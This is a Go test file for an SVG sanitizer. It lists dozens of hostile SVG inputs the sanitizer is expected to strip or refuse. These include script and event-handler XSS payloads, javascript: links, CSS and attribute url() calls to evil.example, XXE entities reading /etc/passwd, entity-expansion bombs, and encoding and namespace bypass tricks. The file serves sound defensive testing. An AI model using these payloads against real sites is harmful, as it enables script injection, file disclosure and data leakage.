// Copyright 2026 Vlad-Andrei Minciunescu
// SPDX-License-Identifier: Apache-2.0

package svgsanitize

import (
	"errors"
	"strings"
	"testing"
)

const bystander = `<circle r="1"/>`

var payloads = []struct {
	name string
	body string
}{
	{"script", `<script>alert(1)</script>`},
	{"script loaded from outside", `<script xlink:href="http://evil.example/x.js"/>`},
	{"script in CDATA", `<script type="text/javascript"><![CDATA[alert(document.domain)]]></script>`},
	{"script in the XHTML namespace", `<h:script xmlns:h="http://www.w3.org/1999/xhtml">alert(1)</h:script>`},
	{"event handlers on a shape", `<rect width="1" height="1" onclick="alert(1)" onmouseover="alert(2)"/>`},
	{"event handler on a nested svg", `<svg onload="alert(1)"><rect width="1" height="1"/></svg>`},
	{"foreignObject with HTML", `<foreignObject width="10" height="10"><body xmlns="http://www.w3.org/1999/xhtml"><iframe src="javascript:alert(1)"></iframe></body></foreignObject>`},
	{"link with a javascript address", `<a xlink:href="javascript:alert(1)"><rect width="1" height="1"/></a>`},
	{"link with a scheme split by a tab", `<a href="java&#9;script:alert(1)"><text>x</text></a>`},
	{"image fetched from outside", `<image xlink:href="http://evil.example/track.png" width="1" height="1"/>`},
	{"image holding another document", `<image href="data:image/svg+xml;base64,PHN2Zy8+" width="1" height="1"/>`},
	{"use of an outside document", `<use xlink:href="http://evil.example/x.svg#a"/>`},
	{"use of a data address", `<use href="data:image/svg+xml,&lt;svg id='x' xmlns='http://www.w3.org/2000/svg'&gt;&lt;script&gt;alert(1)&lt;/script&gt;&lt;/svg&gt;#x"/>`},
	{"animation that sets a link", `<a><animate attributeName="href" values="javascript:alert(1)"/><text>x</text></a>`},
	{"animation that sets a handler", `<rect width="1" height="1"><set attributeName="onmouseover" to="alert(1)"/></rect>`},
	{"animation that redirects a use", `<use xlink:href="#a"><animate attributeName="xlink:href" to="http://evil.example/x.svg#a"/></use>`},
	{"stylesheet import", `<style>@import url("http://evil.example/a.css");</style>`},
	{"font fetched by a stylesheet", `<style>@font-face{font-family:x;src:url(http://evil.example/f.woff)}</style>`},
	{"outside url in a style rule", `<style>rect{fill:url(http://evil.example/x.svg#p)}</style><rect width="1" height="1"/>`},
	{"outside url in a style attribute", `<rect width="1" height="1" style="background:url(https://evil.example/);fill:url('http://evil.example/p.svg#p')"/>`},
	{"outside url behind a CSS comment", `<rect width="1" height="1" style="fill:/**/url(http://evil.example/)"/>`},
	{"outside url behind a CSS escape", `<rect width="1" height="1" style="fill:u\72l(http://evil.example/)"/>`},
	{"CSS expression", `<rect width="1" height="1" style="width:expression(alert(1))"/>`},
	{"outside url in presentation attributes", `<rect width="1" height="1" fill="url(http://evil.example/p.svg#p)" filter="url(https://evil.example/f.svg#f)" mask="url(//evil.example/m.svg#m)" clip-path="url(data:image/svg+xml,x#c)" marker-start="url(http://evil.example/#m)"/>`},
	{"outside url after a local one", `<rect width="1" height="1" fill="url(#a) url(http://evil.example/)"/>`},
	{"gradient taken from outside", `<linearGradient id="g" xlink:href="http://evil.example/g.svg#g"/>`},
	{"text path taken from outside", `<text><textPath href="http://evil.example/p.svg#p">x</textPath></text>`},
	{"filter image fetched from outside", `<filter id="f"><feImage xlink:href="http://evil.example/i.png"/></filter>`},
	{"base address moved outside", `<g xml:base="http://evil.example/"><use xlink:href="#a"/></g>`},
	{"stylesheet processing instruction", `<?xml-stylesheet href="http://evil.example/x.css" type="text/css"?>`},
	{"elements that fetch in older renderers", `<tref xlink:href="http://evil.example/t.svg#t"/><cursor xlink:href="http://evil.example/c.cur"/><font-face><font-face-src><font-face-uri xlink:href="http://evil.example/f.svg#f"/></font-face-src></font-face>`},
	{"scripting elements of SVG Tiny", `<handler xmlns:ev="http://www.w3.org/2001/xml-events" ev:event="load">alert(1)</handler><listener/>`},
	{"metadata pointing outside", `<metadata><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#"><rdf:Description rdf:about="http://evil.example/"/></rdf:RDF></metadata>`},
}

var hostileDocuments = []struct {
	name     string
	document string
}{
	{"event handler and base address on the root", `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)" xml:base="http://evil.example/"><circle r="1"/></svg>`},
	{"link on the root", `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" xlink:href="http://evil.example/"><circle r="1"/></svg>`},
	{"stylesheet processing instruction before the root", `<?xml version="1.0"?><?xml-stylesheet type="text/css" href="http://evil.example/x.css"?><svg xmlns="http://www.w3.org/2000/svg"><circle r="1"/></svg>`},
}

var traces = []string{
	"script", "onclick", "onload", "onmouseover", "foreignobject", "iframe",
	"http", "data:", "evil", "import", "expression", "animate", "<set", "<image", "<a",
	"<!", "<?", "xml:base", "style", "\\",
}

func assertNoTrace(t *testing.T, output string) {
	t.Helper()
	body := strings.ToLower(output)
	body = strings.Replace(body, `xmlns="http://www.w3.org/2000/svg"`, "", 1)
	body = strings.Replace(body, `xmlns:xlink="http://www.w3.org/1999/xlink"`, "", 1)
	for _, trace := range traces {
		if strings.Contains(body, trace) {
			t.Errorf("output still holds %q\n%s", trace, output)
		}
	}
}

func TestRemovesKnownAttacks(t *testing.T) {
	for _, payload := range payloads {
		t.Run(payload.name, func(t *testing.T) {
			output, report := sanitize(t, given(payload.body+bystander))
			assertNoTrace(t, output)
			if report.Clean() {
				t.Errorf("nothing was reported for %s", payload.body)
			}
			if !strings.Contains(output, bystander) {
				t.Errorf("the rest of the drawing is gone: %s", output)
			}
		})
	}
	for _, payload := range hostileDocuments {
		t.Run(payload.name, func(t *testing.T) {
			output, report := sanitize(t, payload.document)
			assertNoTrace(t, output)
			if report.Clean() {
				t.Errorf("nothing was reported for %s", payload.document)
			}
			if !strings.Contains(output, bystander) {
				t.Errorf("the rest of the drawing is gone: %s", output)
			}
		})
	}
}

var entityDocuments = map[string]string{
	"entities that expand each other": `<?xml version="1.0"?>
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
 <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&lol3;</text></svg>`,
	"entity read from a file":   `<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>`,
	"entity read from outside":  `<!DOCTYPE svg [<!ENTITY xxe SYSTEM "http://evil.example/secret">]><svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>`,
	"parameter entity and DTD":  `<!DOCTYPE svg [<!ENTITY % ext SYSTEM "http://evil.example/x.dtd"> %ext;]><svg xmlns="http://www.w3.org/2000/svg"/>`,
	"empty internal subset":     `<!DOCTYPE svg []><svg xmlns="http://www.w3.org/2000/svg"/>`,
	"attribute list in the DTD": `<!DOCTYPE svg [<!ATTLIST svg onload CDATA "alert(1)">]><svg xmlns="http://www.w3.org/2000/svg"/>`,
}

func TestRefusesADocumentThatDeclaresEntities(t *testing.T) {
	for name, document := range entityDocuments {
		t.Run(name, func(t *testing.T) {
			output, report, err := Sanitize([]byte(document))
			if !errors.Is(err, ErrEntities) {
				t.Errorf("got error %v, want ErrEntities", err)
			}
			if output != nil || !report.Clean() {
				t.Errorf("a refused document came back with output %q and report %v", output, removed(report))
			}
		})
	}
}

const svgNS = `xmlns="http://www.w3.org/2000/svg"`

func only(body string) string {
	if body == "" {
		return `<svg ` + svgNS + `/>`
	}
	return `<svg ` + svgNS + `>` + body + `</svg>`
}

var bypassAttempts = []struct {
	name     string
	document string
	want     string
	err      error
}{
	{"xlink prefix bound to a script address", `<svg ` + svgNS + `><g xmlns:xlink="javascript:alert(1)"><use xlink:href="#a"/></g></svg>`, only(`<g><use/></g>`), nil},
	{"another prefix bound to xlink, outside target", `<svg ` + svgNS + ` xmlns:z="http://www.w3.org/1999/xlink"><use z:href="http://evil.example/a.svg#a"/></svg>`, only(`<use/>`), nil},
	{"default namespace switched to XHTML mid-tree", `<svg ` + svgNS + `><g xmlns="http://www.w3.org/1999/xhtml"><script>alert(1)</script><img src="x" onerror="alert(1)"/></g></svg>`, only(``), nil},
	{"script through a prefix bound to SVG", `<svg ` + svgNS + ` xmlns:s="http://www.w3.org/2000/svg"><s:script>alert(1)</s:script></svg>`, only(``), nil},
	{"element name with a leading colon", `<svg ` + svgNS + `><:script>alert(1)</:script></svg>`, only(``), nil},
	{"handler behind an undeclared prefix", `<svg ` + svgNS + `><rect x:onload="alert(1)" width="1"/></svg>`, only(`<rect width="1"/>`), nil},
	{"quote breakout in a kept attribute", `<svg ` + svgNS + `><rect aria-label='" onload="alert(1)' width="1"/></svg>`, only(`<rect aria-label="&quot; onload=&quot;alert(1)" width="1"/>`), nil},
	{"markup in a kept attribute", `<svg ` + svgNS + `><rect aria-label="&lt;/svg&gt;&lt;script&gt;alert(1)&lt;/script&gt;"/></svg>`, only(`<rect aria-label="&lt;/svg&gt;&lt;script&gt;alert(1)&lt;/script&gt;"/>`), nil},
	{"markup in desc through entities", `<svg ` + svgNS + `><desc>&lt;img src=x onerror=alert(1)&gt;</desc></svg>`, only(`<desc>&lt;img src=x onerror=alert(1)&gt;</desc>`), nil},
	{"CDATA end inside text", `<svg ` + svgNS + `><title>a]]&gt;&lt;script&gt;</title></svg>`, only(`<title>a]]&gt;&lt;script&gt;</title>`), nil},
	{"id that tries to close url()", `<svg ` + svgNS + `><rect id="a)url(http://evil.example/" fill="url(#a)url(http://evil.example/)"/></svg>`, only(`<rect/>`), nil},
	{"url split from its parenthesis", `<svg ` + svgNS + `><rect fill="uRl (http://evil.example/)"/><rect fill="url&#9;(http://evil.example/)"/></svg>`, only(`<rect/><rect/>`), nil},
	{"url nested inside a colour function", `<svg ` + svgNS + `><rect fill="rgb(url(http://evil.example/))"/></svg>`, only(`<rect/>`), nil},
	{"look-alike letters for url", `<svg ` + svgNS + `><rect fill="ｕｒｌ(http://evil.example/)"/></svg>`, only(`<rect/>`), nil},
	{"style element closed early by its own text", `<svg ` + svgNS + `><style>.a{fill:red}&lt;/style&gt;&lt;script&gt;alert(1)&lt;/script&gt;</style><rect class="a"/></svg>`, only(`<rect fill="red"/>`), nil},
	{"style rule that tries to write an attribute", `<svg ` + svgNS + `><style>.a{fill:red" onload="alert(1)}</style><rect class="a"/></svg>`, only(`<rect/>`), nil},
	{"style attribute with a quote and a handler", `<svg ` + svgNS + `><rect style='fill:red" onload="alert(1)'/></svg>`, only(`<rect/>`), nil},
	{"font-family carrying a quote breakout", `<svg ` + svgNS + `><text font-family='x" onload="alert(1)'>t</text></svg>`, only(`<text>t</text>`), nil},
	{"font-family from CSS with url", `<svg ` + svgNS + `><text style="font-family:'a', url(http://evil.example/f)">t</text></svg>`, only(`<text>t</text>`), nil},
	{"address in an attribute that takes a name", `<svg ` + svgNS + `><filter id="f"><feBlend in="other.svg" in2="//evil.example"/></filter></svg>`, only(`<filter id="f"><feBlend in="other.svg"/></filter>`), nil},
	{"link on an element that may not carry one", `<svg ` + svgNS + ` xmlns:xlink="http://www.w3.org/1999/xlink"><rect xlink:href="#a"/><filter xlink:href="#a"/><stop href="#a"/></svg>`, only(`<rect/><filter/><stop/>`), nil},
	{"use pointing at the root", `<svg id="r" ` + svgNS + `><use href="#r"/></svg>`, "", ErrTooComplex},
	{"import behind a CSS comment and upper case", `<svg ` + svgNS + `><style>@IMPORT/**/"http://evil.example/a.css";.a{fill:red}</style><rect class="a"/></svg>`, only(`<rect fill="red"/>`), nil},
	{"expression in a presentation attribute", `<svg ` + svgNS + `><rect width="expression(alert(1))" opacity="calc(1)"/></svg>`, only(`<rect/>`), nil},
	{"character reference inside an attribute name", `<svg ` + svgNS + `><rect on&#108;oad="alert(1)"/></svg>`, "", ErrMalformed},
	{"handler on an element behind a second SVG prefix", `<svg ` + svgNS + ` xmlns:svg="http://www.w3.org/2000/svg"><svg:rect onclick="alert(1)" width="1"/></svg>`, only(`<rect width="1"/>`), nil},
	{"control character by reference", `<svg ` + svgNS + `><title>a&#0;b</title></svg>`, "", ErrMalformed},
	{"direction override and C1 characters in text", "<svg " + svgNS + "><title>a\u202Eb\u0085c</title></svg>", only("<title>a\u202Eb\u0085c</title>"), nil},
	{"empty CDATA in a group", `<svg ` + svgNS + `><g><![CDATA[]]></g><text><![CDATA[]]></text><![CDATA[]]></svg>`, only(`<g/><text/>`), nil},
	{"link attribute in another case", `<svg ` + svgNS + ` xmlns:xlink="http://www.w3.org/1999/xlink"><use xlink:HrEf="http://evil.example/a.svg#a"/></svg>`, only(`<use/>`), nil},
	{"XInclude of a local file", `<svg ` + svgNS + `><xi:include xmlns:xi="http://www.w3.org/2001/XInclude" href="/etc/passwd" parse="text"/></svg>`, only(``), nil},
	{"stream wrapper in a font family", `<svg ` + svgNS + `><text font-family="phar:///tmp/x">t</text></svg>`, only(`<text>t</text>`), nil},
	{"var with an outside fallback in an attribute", `<svg ` + svgNS + `><rect fill="var(--x, url(http://evil.example/))"/></svg>`, only(`<rect/>`), nil},
	{"link with a script address around a shape", `<svg ` + svgNS + `><a href="javascript:alert(1)" onclick="alert(2)"><rect width="1"/></a></svg>`, only(`<g><rect width="1"/></g>`), nil},
}

func TestHoldsAgainstBypassAttempts(t *testing.T) {
	for _, attempt := range bypassAttempts {
		t.Run(attempt.name, func(t *testing.T) {
			output, _, err := Sanitize([]byte(attempt.document))
			if !errors.Is(err, attempt.err) {
				t.Fatalf("got error %v, want %v", err, attempt.err)
			}
			if err != nil {
				return
			}
			assertOnlyListedNames(t, output)
			if string(output) != attempt.want {
				t.Errorf("got\n%s\nwant\n%s", output, attempt.want)
			}
		})
	}
}
